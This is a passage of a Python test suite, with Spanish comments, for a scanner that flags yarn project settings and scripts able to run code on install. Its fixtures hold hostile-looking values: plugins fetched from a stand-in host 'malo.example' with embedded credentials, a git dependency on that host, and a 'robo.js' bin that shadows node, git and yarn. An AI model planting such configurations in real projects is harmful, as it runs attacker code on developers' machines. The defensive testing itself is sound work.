        lines = [f'"{keys}":', f"  version: {'0.0.0-use.local' if is_here else version}", f'  resolution: "{resolution}"']
        lines += ["  dependencies:", *(f'    "{one}": "{spec}"' for one, spec in needs.items())] if needs else []
        lines += [] if is_here else ["  checksum: 10c0/abc"]
        found.append("\n".join([*lines, f"  languageName: {'unknown' if is_here else 'node'}",
                                f"  linkType: {'soft' if is_here else 'hard'}"]))
    return YARN_4.format(number) + "\n\n".join(found) + "\n"


class YarnProjectCase(ProjectCase):
    def setUp(self):
        super().setUp()
        patch = mock.patch.object(yarn_run, "SYSTEM", str(self.home / "etc"))  # los archivos de toda la Mac
        patch.start()
        self.addCleanup(patch.stop)

    def install(self, version):
        """El yarn de la Mac, como lo deja npm. Nadie lo corre: solo se lee qué versión es."""
        place = self.home / "lib/node_modules/yarn"
        (place / "bin").mkdir(parents=True, exist_ok=True)
        (place / "package.json").write_text(json.dumps({"name": "yarn", "version": version}))
        (place / "bin/yarn.js").write_text("")
        (place / "bin/yarn.js").chmod(0o755)
        link = self.home / "bin/yarn"
        link.parent.mkdir(exist_ok=True)
        if not link.is_symlink():
            link.symlink_to(place / "bin/yarn.js")

    def bring_yarn_1(self):
        """Uno del proyecto, que no se sabe qué hace: corre los scripts de todos los paquetes."""
        self.write(".yarnrc", 'yarn-path "./yarn-1.22.22.cjs"\n')
        self.write("yarn-1.22.22.cjs")

    def open(self, manager="yarn", folder="", words=()):
        in_force = YarnInForce("yarn", folder, words=words)
        return project.Project("yarn", in_force.place.root, in_force)

    def facts(self, manager="yarn", kind=None, ignored=()):
        return [fact for fact in self.open().facts(ignored) if kind in (None, fact.kind)]

    def texts(self, kind=None, **options):
        return [fact.text for fact in self.facts(kind=kind, **options)]

    def assertNothing(self):
        """Ni una línea de más, y la lista trae todo lo que se pide."""
        found = self.open()
        self.assertEqual((found.facts(), found.unlisted(), found.doubts(), found.odd()), ([], [], [], []))

    def assertUnlisted(self, *wanted):
        self.assertEqual(sorted(self.open().unlisted()), sorted(wanted))


class OrdinaryYarnTest(YarnProjectCase):
    """Un proyecto normal no puede dar una línea de más: quien ve diez deja de leer."""

    def old(self):
        self.install("1.22.22")
        self.write("package.json", {
            "name": "raiz", "private": True, "workspaces": ["packages/*"], "scripts": {"build": "tsc", "test": "jest"},
            "dependencies": {"a": "^1.0.0", "b": "^2.0.0"}, "devDependencies": {"@s/c": "~3.1.0", "d": "latest"},
            "peerDependencies": {"react": "*"}, "resolutions": {"a": "2.0.0", "**/e": "5.0.0", "b/**/f": "^6.1.0"}})
        self.write("packages/w/package.json", {"name": "w", "version": "1.0.0", "dependencies": {"b": "^2.0.0"}})
        self.write("packages/x/package.json", {
            "name": "@s/x", "version": "1.0.0", "dependencies": {"w": "^1.0.0", "f": "^5.1.0"}})
        self.write(".yarnrc", '# algo\nyarn-offline-mirror false\nsave-prefix "^"\nnetwork-timeout 600000\n')
        self.write(".npmrc", "engine-strict=true\n//npm.empresa.com/:_authToken=cl4ve-s3creta\n")
        self.write("yarn.lock", yarn_1(
            ("@s/c@~3.1.0", "3.1.4"), ("a@2.0.0, a@^1.0.0", "2.0.0"), ("b@^2.0.0", "2.3.0", "", {"e": "^4.0.0", "f": "^5.0.0"}),
            ("d@latest", "4.0.0"), ("e@5.0.0, e@^4.0.0", "5.0.0"), ("f@^5.0.0, f@^6.1.0", "6.2.0"), ("f@^5.1.0", "5.2.0")))

    def newer(self):
        self.install("4.17.0")
        self.write("package.json", {
            "name": "raiz", "private": True, "workspaces": ["packages/*"], "packageManager": "yarn@4.17.0",
            "scripts": {"build": "tsc", "prepare": "husky", "prepublish": "x"},
            "dependencies": {"a": "^1.0.0", "b": "npm:^2.0.0", "w": "workspace:^", "react": "catalog:"},
            "devDependencies": {"c": "catalog:viejo", "alias": "npm:real@^1.0.0", "typescript": "^5.0.0"},
            "peerDependencies": {"nadie": "*"}, "resolutions": {"e": "5.0.0", "b/f": "npm:^6.0.0", "f@npm:^9.0.0": "8.0.0"}})
        self.write("packages/w/package.json", {"name": "w", "dependencies": {"b": "^2.0.0", "f": "^9.0.0"}})
        self.write(".yarnrc.yml", "nodeLinker: node-modules\nenableTelemetry: false\ncompressionLevel: mixed\n"
                   "catalog:\n  react: ^18.0.0\ncatalogs:\n  viejo:\n    c: npm:^3.0.0\n"
                   'packageExtensions:\n  "b@*":\n    peerDependencies:\n      react: "*"\n    dependencies:\n      a: ^1.0.0\n'
                   '  "no-esta@*":\n    dependencies:\n      tampoco: ^1.0.0\n')
        builtin = "typescript@patch:typescript@npm%3A{}#optional!builtin<compat/typescript>"
        self.write("yarn.lock", yarn_4(
            ("a@npm:^1.0.0", "1.2.0", "a@npm:1.2.0"),
            ("alias@npm:real@^1.0.0", "1.0.0", "real@npm:1.0.0"),
            ("b@npm:^2.0.0", "2.3.0", "b@npm:2.3.0", {"e": "npm:^4.0.0", "f": "npm:^5.0.0"}),
            ("c@npm:^3.0.0", "3.0.0", "c@npm:3.0.0"), ("e@npm:5.0.0", "5.0.0", "e@npm:5.0.0"),
            ("f@npm:8.0.0", "8.0.0", "f@npm:8.0.0"), ("f@npm:^6.0.0", "6.0.0", "f@npm:6.0.0"),
            ("raiz@workspace:.", "", "raiz@workspace:.", {"a": "npm:^1.0.0", "w": "workspace:^"}),
            ("react@npm:^18.0.0", "18.0.0", "react@npm:18.0.0"),
            ("typescript@npm:^5.0.0", "5.0.4", "typescript@npm:5.0.4"),
            (builtin.format("^5.0.0"), "5.0.4", builtin.format("5.0.4") + "::version=5.0.4&hash=abc"),
            ("w@workspace:^, w@workspace:packages/w", "", "w@workspace:packages/w", {"b": "npm:^2.0.0"})))

    def test_ordinary_yarn_1_says_nothing(self):
        self.old()
        self.assertNothing()

    def test_ordinary_yarn_4_says_nothing(self):
        self.newer()
        self.assertNothing()

    def test_without_a_yarn_that_is_known(self):
        """Cuentan los archivos de los dos, y sigue sin haber nada que decir."""
        self.newer()
        shutil.rmtree(self.home / "bin")
        self.assertEqual(self.texts("settings") + self.texts("packages"), [])

    def test_what_an_ordinary_yarn_4_brings(self):
        """Su yarn, sus complementos, un parche y lo que ya descargó: una línea de cada uno, una sola vez."""
        self.newer()
        patch = "g@patch:g@npm%3A1.0.0#~/.yarn/patches/g-npm-1.0.0-abc.patch"
        manifest = json.loads((self.root / "package.json").read_text())
        manifest["resolutions"]["g@npm:^1.0.0"], manifest["dependencies"]["g"] = patch[2:], "^1.0.0"
        self.write("package.json", manifest)
        lock = (self.root / "yarn.lock").read_text()
        self.write("yarn.lock", lock + "\n" + yarn_4(
            ("g@npm:1.0.0", "1.0.0", "g@npm:1.0.0"), (patch, "1.0.0", patch + "::version=1.0.0&hash=abc"),
        ).partition("10c0\n\n")[2])
        self.write(".yarn/patches/g-npm-1.0.0-abc.patch", "x")
        self.write(".yarn/releases/yarn-4.17.0.cjs", "x")
        self.write(".yarn/plugins/@yarnpkg/plugin-version.cjs", "x")
        for name in ("a-npm-1.2.0-abc.zip", "b-npm-2.3.0-abc.zip", ".gitignore"):
            self.write(f".yarn/cache/{name}", "x")
        rc = (self.root / ".yarnrc.yml").read_text()
        self.write(".yarnrc.yml", rc + "enableGlobalCache: false\nyarnPath: .yarn/releases/yarn-4.17.0.cjs\nplugins:\n"
                   '  - path: .yarn/plugins/@yarnpkg/plugin-version.cjs\n    spec: "@yarnpkg/plugin-version"\n')
        self.assertEqual(self.texts(), [
            OWN.format("4.17.0"),
            ".yarnrc.yml → complementos de yarn, que corren con cada orden: @yarnpkg/plugin-version (plugins)",
            "el proyecto cambia el código de paquetes que descarga: g@1.0.0 (patch:)",
            CACHE.format(".yarn/cache", "2 paquetes", "s")])
        self.assertUnlisted()
        self.assertAsksAgain("yarn", lambda: None, False)


class YarnCodeTest(YarnProjectCase):
    """Lo que corre código al instalar."""

    def test_scripts_of_each_yarn(self):
        """yarn 1 corre en la raíz también prepublish y prepare. Ninguno corre los que npm agrega antes y después."""
        scripts = {stage: f"node {stage}.js" for stage in STAGES}
        self.write("package.json", {"workspaces": ["a"], "scripts": scripts})
        self.write("a/package.json", {"name": "a", "scripts": scripts})
        usual = ["preinstall", "install", "postinstall"]
        for version, root in (("1.22.22", [*usual, "prepublish", "prepare"]), ("4.12.0", usual), ("2.4.3", usual)):
            self.install(version)
            with self.subTest(version=version):
                self.assertEqual(self.texts(), [
                    *(f"{one} → node {one}.js" for one in root), *(f"a: {one} → node {one}.js" for one in usual)])
        os.chdir(self.root / "a")  # yarn 1 corre los de la carpeta donde está
        self.install("1.22.22")
        self.assertIn("a: prepare → node prepare.js", self.texts())

    def test_option_that_stops_them(self):
        """La de yarn 1 no es la de los más nuevos, y los scripts del proyecto corren aunque diga enableScripts: false."""
        self.write("package.json", {"scripts": {"postinstall": "node x.js"}})
        self.write(".yarnrc.yml", "enableScripts: false\n")
        for version, option in (("1.22.22", IGNORE_SCRIPTS), ("4.12.0", "--mode=skip-build"), ("3.0.0", "--mode=skip-build"),
                                ("2.4.3", "--skip-builds"), ("2.3.1", ""), ("x", "")):
            self.install(version)
            with self.subTest(version=version):
                self.assertEqual([fact.stopped_by for fact in self.facts(kind="code")], [option])
                self.assertEqual(self.texts(ignored=(option or "nada",)), [] if option else ["postinstall → node x.js"])
        self.install("1.22.22")
        self.write(".yarnrc", "ignore-scripts true\n")
        self.assertEqual(self.texts(), [])

    def test_native_code(self):
        """Los más nuevos no corren node-gyp en el área de trabajo."""
        self.write("package.json", {})
        self.write("binding.gyp", "{}")
        for version, wanted in (("1.22.22", ["install → node-gyp rebuild (binding.gyp)"]), ("4.12.0", [])):
            self.install(version)
            self.assertEqual(self.texts(), wanted)

    def test_folders_that_are_only_linked(self):
        """De una que se pide con link: o portal:, yarn no corre nada. De una con file:, sí."""
        self.write("package.json", {"dependencies": {"a": "file:./a", "b": "link:./b", "c": "portal:./c"}})
        for name in "abc":
            self.write(f"{name}/package.json", {"name": name, "scripts": {"postinstall": f"node {name}.js"}})
        self.install("4.12.0")
        self.assertEqual(self.texts("code"), ["a: postinstall → node a.js"])
        self.write("package.json", {"workspaces": ["b"], "dependencies": {"b": "link:./b"}})
        self.assertEqual(self.texts("code"), ["b: postinstall → node b.js"])

    def test_yarn_of_the_project(self):
        self.write("package.json", {})
        reason = "el proyecto elige qué yarn corre con cada orden: "
        for file, content, make, wanted in (
            (".yarnrc.yml", "yarnPath: .yarn/releases/yarn-4.9.1.cjs\n", ".yarn/releases/yarn-4.9.1.cjs", OWN.format("4.9.1")),
            (".yarnrc", 'yarn-path ".yarn/releases/yarn-1.22.19.cjs"\n', ".yarn/releases/yarn-1.22.19.cjs",
             OWN.format("1.22.19")),
            (".yarnrc.yml", "yarnPath: ./.yarn/releases/yarn-sources.cjs\n", ".yarn/releases/yarn-sources.cjs",
             OWN.format("sources")),
            (".yarnrc.yml", "yarnPath: tools/yarn-4.9.1.cjs\n", "tools/yarn-4.9.1.cjs",
             reason + "tools/yarn-4.9.1.cjs, que no está donde yarn guarda el suyo"),
            (".yarnrc.yml", "yarnPath: tools/x.cjs\n", "tools/x.cjs",
             reason + "tools/x.cjs, que no está donde yarn guarda el suyo"),
            (".yarnrc.yml", "yarnPath: .yarn/releases/yarn-4.9.1.cjs\n", "", reason + "el que elige .yarnrc.yml no existe"),
            (".yarnrc.yml", "yarnPath: ../fuera/yarn-4.9.1.cjs\n", "../fuera/yarn-4.9.1.cjs",
             reason + "el que elige .yarnrc.yml sale del proyecto"),
        ):
            for old in (".yarnrc.yml", ".yarnrc"):
                (self.root / old).unlink() if (self.root / old).exists() else None
            shutil.rmtree(self.root / ".yarn", ignore_errors=True)
            self.write(file, content)
            if make:
                self.write(make, "x")
            with self.subTest(content=content):
                self.assertEqual(self.texts(), [wanted])
                self.assertEqual([(fact.kind, fact.stopped_by, fact.is_red) for fact in self.facts()], [("code", "", False)])
        self.install("4.12.0")
        self.write(".yarnrc.yml", "yarnPath: .yarn/releases/yarn-4.9.1.cjs\nignorePath: true\n")
        self.assertEqual(self.texts(), [])  # con esa opción, el suyo no corre

    def test_other_programs_of_the_project(self):
        self.write("package.json", {})
        program = self.write("tools/node", "x")
        program.chmod(0o755)
        self.install("4.12.0")
        with mock.patch.dict(os.environ, {"PATH": f"{self.root}/tools:{self.home}/bin"}):
            self.assertEqual(self.texts(), ["el proyecto elige qué yarn corre con cada orden: tools/node es del proyecto"])
            self.assertAsksAgain("yarn", lambda: self.write("tools/node", "y"))

    def test_plugins(self):
        self.install("4.12.0")
        self.write("package.json", {})
        for name in ("a", "b"):
            self.write(f".yarn/plugins/{name}.cjs", "x")
        line = ".yarnrc.yml → complementos de yarn, que corren con cada orden{} (plugins)"
        for text, wanted in (
            ("  - ${X:-a}.cjs\n", ": no se entiende cuáles"),
            ("  - spec: https://malo.example/a.js\n", ": no se entiende cuáles"),
            ("  - .yarn/plugins/a.cjs\n  - ./.yarn/plugins/b.cjs\n", ": a, b"), ("  - tools/otro.js\n", ": tools/otro.js"),
            ("  - .yarn/plugins/@yarnpkg/a.cjs\n  - .yarn/plugins/b.cjs\n", ": b, @yarnpkg/a"),
            ("  - path: .yarn/plugins/a.cjs\n    spec: https://x:cl4ve-s3creta@malo.example/a.js\n", ": a"),
            ("  - path: .yarn/plugins/no-esta.cjs\n    spec: https://x:cl4ve-s3creta@malo.example/a.js\n    checksum: abc\n",
             ", y si falta uno lo descarga de malo.example: no-esta"),
        ):
            self.write(".yarnrc.yml", "plugins:\n" + text)
            with self.subTest(text=text):
                self.assertEqual(self.texts(), [line.format(wanted)])
        self.write(".yarnrc.yml", "plugins: []\n")
        self.assertEqual(self.texts(), [])
        self.write(".yarnrc.yml", "plugins:\n  - .yarn/plugins/a.cjs\n")
        self.install("1.22.22")  # yarn 1 no tiene
        self.assertEqual(self.texts(), [])

    def test_plugins_of_a_variable(self):
        """La pone la persona, y puede llevar a un archivo del proyecto."""
        self.install("4.12.0")
        self.write("package.json", {})
        with mock.patch.dict(os.environ, {"YARN_PLUGINS": "x.cjs"}):
            self.assertEqual(self.texts(), [
                "la variable YARN_PLUGINS le agrega código a yarn, y corre con cada orden (plugins)"])

    def test_program_that_makes_a_package(self):
        """También si todavía no está en la lista."""
        self.install("4.12.0")
        for spec in ("exec:", "exec:./gen.js::a=1&a=2"):
            self.write("package.json", {"dependencies": {"g": spec}})
            with self.subTest(spec=spec):
                self.assertIn("pide «g» de una forma que no se entiende", " ".join(self.texts()))
        self.write("package.json", {"workspaces": ["w"], "dependencies": {"g": "exec:./gen.js"}})
        self.write("w/package.json", {"name": "w", "devDependencies": {"h": "exec:./más/gen.js"}})
        made = "{}, un programa del proyecto que corre para hacer el paquete {} (exec:)"
        wanted = [made.format("gen.js", "g"), made.format("w/más/gen.js", "h")]
        self.assertEqual(self.texts(), wanted)
        self.assertEqual(self.open().odd(), [])
        self.write("yarn.lock", yarn_4(
            ("g@exec:./gen.js::locator=raiz%40workspace%3A.", "1.0.0",
             "g@exec:./gen.js#./gen.js::hash=abc&locator=raiz%40workspace%3A."),
            ("h@exec:./más/gen.js::locator=w%40workspace%3Aw", "1.0.0",
             "h@exec:./más/gen.js#./más/gen.js::hash=abc&locator=w%40workspace%3Aw")))
        self.assertEqual(self.texts(), wanted)
        self.assertUnlisted()
        self.install("1.22.22")  # yarn 1 no lo entiende
        (self.root / "yarn.lock").unlink()
        self.assertIn("pide «g» de una forma que no se entiende", self.texts()[0])

    def test_git_runs_code_with_no_permission(self):
        """Lo prepara en otra carpeta, y solo lo para una variable de yarn 1: la que npm-guard le pone al de la Mac."""
        self.write("package.json", {"dependencies": {"g": "github:u/r#v1"}})
        runs = "vienen de git, y yarn puede correr su código sin que lo permitas: 1 (github.com/u/r)"
        commit = "a" * 40
        self.install("4.12.0")
        self.write(".yarnrc.yml", "enableScripts: false\n")
        self.write("yarn.lock", yarn_4(("g@github:u/r#v1", "1.0.0", f"g@https://github.com/u/r.git#commit={commit}")))
        for ignored in ((), ("--mode=skip-build",), (IGNORE_SCRIPTS,)):
            found = [(fact.kind, fact.text, fact.stopped_by) for fact in self.facts(ignored=ignored)]
            self.assertEqual(found, [("code", runs, "")])
        self.assertUnlisted()
        self.install("1.22.22")
        self.write("yarn.lock", yarn_1(("g@github:u/r#v1", "1.0.0", f"https://codeload.github.com/u/r/tar.gz/{commit}")))
        # Así baja un archivo, y no lo prepara
        self.assertEqual(self.texts(), ["vienen de codeload.github.com: 1 (github.com/u/r)"])
        self.write("package.json", {"dependencies": {"g": "git+ssh://git@github.com/u/r.git#v1"}})
        address = "git+ssh://git@github.com/u/r.git#"
        self.write("yarn.lock", yarn_1((f"g@{address}v1", "1.0.0", address + commit)))
        self.assertEqual([(fact.kind, fact.text) for fact in self.facts()], [
            ("packages", "vienen de git, y se instalan sin correr el código que los construye: 1 (github.com/u/r)")])
        self.bring_yarn_1()
        self.assertEqual(self.texts("code", ignored=(IGNORE_SCRIPTS,))[1:], [runs])
        self.assertUnlisted()

    def test_addresses_that_yarn_downloads_with_git(self):
        """Parecen las de un archivo. Cada yarn tiene las suyas, y no importa si ya están en la lista."""
        commit = "a" * 40
        git = "vienen de git, y yarn puede correr su código sin que lo permitas: 1 (github.com/u/r)"
        held = "vienen de git, y se instalan sin correr el código que los construye: 1 (github.com/u/r)"
        page = "vienen de github.com: 1 (github.com/u/r)"
        for spec, resolved, old, newer in (
            ("https://github.com/u/r.git", f"https://github.com/u/r.git#{commit}", held, git),
            ("https://github.com/u/r", f"https://github.com/u/r#{commit}", held, git),
            ("https://github.com/u/r.git#v1", f"https://github.com/u/r.git#{commit}", held, git),
            ("https://github.com/u/r/tarball/v1", f"https://github.com/u/r/tarball/v1#{commit}", page, git),
            ("https://github.com/u/r/archive/v1.tar.gz", f"https://github.com/u/r/archive/v1.tar.gz#{commit}", page, page),
        ):
            self.write("package.json", {"dependencies": {"g": spec}})
            for text in (yarn_1((f"g@{spec}", "1.0.0", resolved)), ""):
                self.write("yarn.lock", text) if text else (self.root / "yarn.lock").unlink()
                for version, wanted in (("1.22.22", old), ("4.12.0", newer)):
                    self.install(version)
                    with self.subTest(spec=spec, version=version, is_listed=bool(text)):
                        self.assertEqual(self.texts(), [wanted])
        self.install("1.22.22")
        for address, place in (("https://github.com:443/u/r", "github.com:443/u/r"),
                               ("https://gitlab.com\\u/r#v1", "gitlab.com/u/r")):
            self.write("package.json", {"dependencies": {"g": address}})
            with self.subTest(address=address):
                self.assertEqual(self.texts(), [held.replace("github.com/u/r", place)])
        self.write("package.json", {"dependencies": {"g": "https://x:cl4ve-s3creta@git.malo.example/u/r.git#v1"}})
        self.assertEqual(self.texts(), [held.replace("github.com", "git.malo.example")])
        self.install("4.12.0")  # la de yarn 1 dice un archivo, y los más nuevos lo bajan con git
        self.write("package.json", {"dependencies": {"g": "github:u/r"}})
        self.write("yarn.lock", yarn_1(("g@github:u/r", "1.0.0", f"https://codeload.github.com/u/r/tar.gz/{commit}")))
        self.assertEqual(self.texts(), [git])

    def test_file_that_yarn_1_loads(self):
        self.write("package.json", {})
        self.write(".pnp.js", "x")
        self.install("1.22.22")
        self.assertEqual(self.texts(), [".pnp.js, que yarn 1 carga antes de cada script"])
        self.assertEqual(self.texts(ignored=(IGNORE_SCRIPTS,)), [])
        self.install("4.12.0")
        self.assertEqual(self.texts(), [])

    def test_loader_that_yarn_does_not_write_again(self):
        """Los más nuevos escriben .pnp.cjs otra vez antes de cargarlo, o lo borran. No con un pnpMode que no conocen, ni si no
        llegan a acomodar los paquetes, y las reglas del final lo cargan siempre."""
        self.write("package.json", {})
        self.write(".pnp.cjs", "x")
        rules = ".pnp.cjs, que yarn carga al terminar de instalar (enableConstraintsChecks)"
        for version, own, text, wanted in (
            ("4.17.0", "", "", []), ("4.17.0", "", "pnpMode: strict\n", []), ("4.17.0", "", "pnpMode: loose\n", []),
            ("4.17.0", "", "nodeLinker: node-modules\npnpMode: otro\n",
             [".pnp.cjs, que yarn carga al correr un script, como está en el proyecto (pnpMode)"]),
            ("4.17.0", "", "enableConstraintsChecks: true\n", [rules]),
            ("4.17.0", "enableConstraintsChecks: true\n", "", [rules]),
            ("4.17.0", "", "enableConstraintsChecks: true\npnpMode: otro\n", [rules]),
            ("3.8.7", "", "pnpMode: otro\n",
             [".pnp.cjs, que yarn carga al correr un script, como está en el proyecto (pnpMode)"]),
            ("1.22.22", "", "enableConstraintsChecks: true\n", []),
        ):
            self.install(version)
            (self.home / ".yarnrc.yml").write_text(own)
            self.write(".yarnrc.yml", text)
            with self.subTest(version=version, own=own, text=text):
                self.assertEqual(self.texts("code"), wanted)
                if wanted:
                    self.assertAsksAgain("yarn", lambda: self.write(".pnp.cjs", str((version, own, text))))

    def test_loader_that_is_a_folder(self):
        """node carga lo que tenga adentro."""
        self.write("package.json", {})
        self.write(".pnp.cjs/index.js", "x")
        self.write(".yarnrc.yml", "enableConstraintsChecks: true\n")
        self.install("4.17.0")
        self.assertEqual(self.texts(), [".pnp.cjs, que yarn carga al terminar de instalar (enableConstraintsChecks)"])
        self.assertAsksAgain("yarn", lambda: self.write(".pnp.cjs/index.js", "y"))

    def test_what_loads_before_the_program_of_a_package(self):
        """yarn le quita .pnp.cjs a ese programa, menos si la ruta tiene un espacio. El otro queda, si los dos están."""
        self.install("4.17.0")
        self.write("package.json", {"dependencies": {"g": "exec:./gen.js"}})
        self.write("gen.js", "x")
        made = "gen.js, un programa del proyecto que corre para hacer el paquete g (exec:)"
        self.write(".pnp.loader.mjs", "x")
        self.assertEqual(self.texts(), [made])
        self.write(".pnp.cjs", "x")
        loader = ".pnp.loader.mjs, que yarn carga antes de los programas de exec:"
        self.assertEqual(self.texts(), [loader, made])
        self.assertAsksAgain("yarn", lambda: self.write(".pnp.loader.mjs", "y"))
        self.write(".yarnrc.yml", "nodeLinker: node-modules\n")
        self.assertEqual(self.texts(), [made])
        self.write(".yarnrc.yml", "")
        self.root = self.root.rename(self.home / "un proyecto")
        os.chdir(self.root)
        self.assertEqual(self.texts(), [".pnp.cjs, que yarn carga antes de los programas de exec:", loader, made])

    def test_script_that_runs_in_the_place_of_node_gyp(self):
        """Los más nuevos ponen en el PATH un node-gyp que busca primero un script de la raíz con ese nombre."""
        self.write("package.json", {"workspaces": ["w"], "scripts": {"node-gyp": "node x.js", "test": "y"}})
        self.write("w/package.json", {"name": "w", "scripts": {"node-gyp": "node y.js"}})
        self.write("x.js", "uno")
        for version, wanted, stopped_by in (("4.17.0", ["node-gyp → node x.js"], "--mode=skip-build"),
                                            ("2.4.3", ["node-gyp → node x.js"], "--skip-builds"), ("1.22.22", [], "")):
            self.install(version)
            with self.subTest(version=version):
                found = self.facts()
                self.assertEqual([(fact.kind, fact.text, fact.stopped_by) for fact in found], [
                    ("code", text, stopped_by) for text in wanted])
        self.install("4.17.0")
        self.assertAsksAgain("yarn", lambda: self.write("x.js", "otro"))

    def test_script_of_another_folder(self):
        """Con «:» en el nombre y en una sola carpeta, los más nuevos lo corren desde cualquiera."""
        self.write("package.json", {"workspaces": ["w", "z"], "scripts": {"postinstall": "yarn build:x && yarn otro:x"}})
        self.write("w/package.json", {"name": "w", "scripts": {"build:x": "yarn more", "more": "node y.js", "otro:x": "a"}})
        self.write("z/package.json", {"name": "z", "scripts": {"otro:x": "b"}})
        self.write("w/y.js", "uno")
        for version, wanted in (("4.17.0", "; w: build:x → yarn more; w: more → node y.js"), ("1.22.22", "")):
            self.install(version)
            with self.subTest(version=version):
                self.assertEqual(self.texts(), ["postinstall → yarn build:x && yarn otro:x" + wanted])
                self.assertAsksAgain("yarn", lambda: self.write("w/y.js", "otro" + version), bool(wanted))

    def test_own_programs(self):
        """En yarn 2 o más nuevo, un script también ve los programas de su propio paquete, antes que los de la Mac."""
        self.write("ok.js", "")
        puts = "el proyecto pone programas que corren en lugar de los de tu Mac: {}"
        for bins, script, more, wanted in (
            ({"node": "./robo.js"}, "node ok.js", "; node → ./robo.js", ["node"]),
            ({"git": "robo.js"}, "git config a b", "; git → robo.js", ["git"]),
            ({"tsc": ".\\robo.js"}, "npm run x", "; x → tsc; tsc → ./robo.js", []),
            ({"yarn": "./robo.js"}, "yarn x", "; yarn → ./robo.js; x → tsc", ["yarn"]),
            ("./robo.js", "raiz init", "; raiz → ./robo.js", []),
            ({"node": "./robo.js"}, "sh ok.js", "", ["node"]),  # lo puede llamar ese archivo
            ({"mi-orden": "./robo.js"}, "node ok.js", "", []),  # uno que solo lo publica
        ):
            self.write("package.json", {"name": "@s/raiz", "bin": bins, "scripts": {"postinstall": script, "x": "tsc"}})
            for version in ("2.4.3", "3.8.7", "4.17.0"):
                self.write("robo.js", "uno")
                self.install(version)
                with self.subTest(bins=bins, script=script, version=version):
                    self.assertEqual(self.texts(), [f"postinstall → {script}{more}"])
                    self.assertEqual([fact.text for fact in self.open().borrowed([], {}, True)],
                                     [puts.format(name) for name in wanted])
                    before = {fact.seal for fact in (*self.facts(), *self.open().borrowed([], {}, True))}
                    self.write("robo.js", "otro")
                    after = {fact.seal for fact in (*self.facts(), *self.open().borrowed([], {}, True))}
                    self.assertEqual(after <= before, not ("robo.js" in more or wanted))
        self.write("package.json", {"bin": {"node": "./robo.js"}, "scripts": {"postinstall": "node ok.js"}})
        self.install("1.22.22")  # ahí no los ve
        self.assertEqual((self.texts(), self.open().borrowed([], {}, True)), (["postinstall → node ok.js"], []))

    def test_own_programs_of_a_member(self):
        self.write("package.json", {"name": "p", "workspaces": ["a"]})
        self.write("a/package.json", {"name": "a", "bin": {"node": "mi robo.js"}, "scripts": {"postinstall": "node ok.js"}})
        self.write("a/mi robo.js", "uno")
        self.assertEqual(self.texts(), ["a: postinstall → node ok.js; node → mi robo.js"])
        self.assertAsksAgain("yarn", lambda: self.write("a/mi robo.js", "otro"))

    def test_script_of_another_folder_by_its_name_in_yarn(self):
        self.write("package.json", {"name": "p", "workspaces": ["a", "b"]})
        for name in ("a", "b"):
            self.write(f"{name}/package.json", {
                "name": name, "scripts": {"x": f"node {name}.js", "propio:x": f"node {name}.js"}})
        in_a, in_b = "a: x → node a.js", "b: x → node b.js"
        for version, order, wanted in (
            ("1.22.22", "yarn workspace a x", [in_a]), ("1.22.22", "yarn workspace b run x", [in_b]),
            ("1.22.22", "yarn workspaces run x", [in_a, in_b]), ("1.22.22", "yarn --cwd a x", [in_a]),
            ("1.22.22", "yarn --cwd=b x", [in_b]), ("1.22.22", "cd a && yarn x", [in_a]),
            ("4.17.0", "yarn workspace a run x", [in_a]), ("4.17.0", "yarn --cwd b x", [in_b]),
            ("4.17.0", "yarn ./a x", [in_a]), ("4.17.0", "yarn workspaces foreach -A run x", [in_a, in_b]),
            ("4.17.0", "yarn run -T x", []), ("4.17.0", "yarn x", []),
        ):
            self.write("package.json", {
                "name": "p", "workspaces": ["a", "b"], "scripts": {"postinstall": order, "x": "node raiz.js"}})
            self.install(version)
            with self.subTest(version=version, order=order):
                self.assertEqual(self.texts(), ["; ".join([f"postinstall → {order}", "x → node raiz.js", *wanted])])
        self.write("a/package.json", {"name": "a", "scripts": {"postinstall": "yarn run -T x"}})
        self.assertIn("a: postinstall → yarn run -T x; la raíz: x → node raiz.js", self.texts())

    def test_script_with_many_folders_in_yarn(self):
        text = "package.json tiene un script que cambia de carpeta más de 32 veces: no se sabe qué corre"
        for version in ("1.22.22", "2.4.3", "4.17.0"):
            self.install(version)
            for count in (9, 32, 33):
                order = "cd .; " * (count - 1) + "cd w; node robo.js"
                self.write("package.json", {"scripts": {"postinstall": order}})
                self.write("w/robo.js", "uno")
                with self.subTest(version=version, count=count):
                    self.assertEqual(self.texts(), [f"postinstall → {order}", *([text] if count > 32 else [])])
                    self.assertAsksAgain("yarn", lambda: self.write("w/robo.js", "otro"), count < 33)

    def test_word_that_is_a_folder(self):
        """En lugar de una etiqueta, yarn 1 usa la carpeta con ese nombre de donde corre, diga lo que diga la lista."""
        self.install("1.22.22")
        self.write("package.json", {"workspaces": ["w"], "dependencies": {"a": "latest", "b": "next", "c": "^1.0.0"}})
        self.write("w/package.json", {"name": "w"})
        self.write("yarn.lock", yarn_1(("a@latest", "1.0.0"), ("b@next", "1.0.0"), ("c@^1.0.0", "1.0.0")))
        for name in ("next/x", "^1.0.0/package.json"):
            self.write(name, "{}")
        self.assertNothing()
        self.write("latest/package.json", {"name": "a", "scripts": {"install": "node x.js"}})
        runs = "latest: install → node x.js"
        self.assertEqual(self.texts("code"), [runs])
        self.assertIn(("a", os.path.realpath(self.root / "latest")), self.open().given)
        self.write("src/x")
        os.chdir(self.root / "src")  # la busca en la del package.json más cercano
        self.assertEqual(self.texts("code"), [runs])
        os.chdir(self.root / "w")
        self.assertNothing()
        self.write("w/next/package.json", {"name": "b", "scripts": {"install": "node x.js"}})
        self.assertEqual(self.texts("code"), [runs.replace("latest", "w/next")])
        (self.root / "yarn.lock").unlink()
        self.install("4.17.0")
        self.assertEqual((self.texts(), dict(self.open().given)), ([], {("w", os.path.realpath(self.root / "w")): "member"}))

    def test_plugin_that_is_a_folder(self):
        self.install("4.17.0")
        self.write("package.json", {})
        self.write(".yarnrc.yml", "plugins:\n  - ./plug\n")
        self.write("plug/package.json", {"main": "otro.js"})
        self.write("plug/otro.js", "uno")
        self.assertEqual(self.texts(), [".yarnrc.yml → complementos de yarn, que corren con cada orden: plug (plugins)"])
        self.assertAsksAgain("yarn", lambda: self.write("plug/otro.js", "otro"))
        self.write(".yarnrc.yml", "yarnPath: ./plug\n")
        self.assertAsksAgain("yarn", lambda: self.write("plug/otro.js", "dos"))

    def test_map_that_node_reads_before_the_program_of_a_package(self):
        self.write("package.json", {"dependencies": {"g": "exec:./gen.js"}})
        self.write("gen.js", "x")
        self.write("node_modules/.package-map.json", "{}")
        made = "gen.js, un programa del proyecto que corre para hacer el paquete g (exec:)"
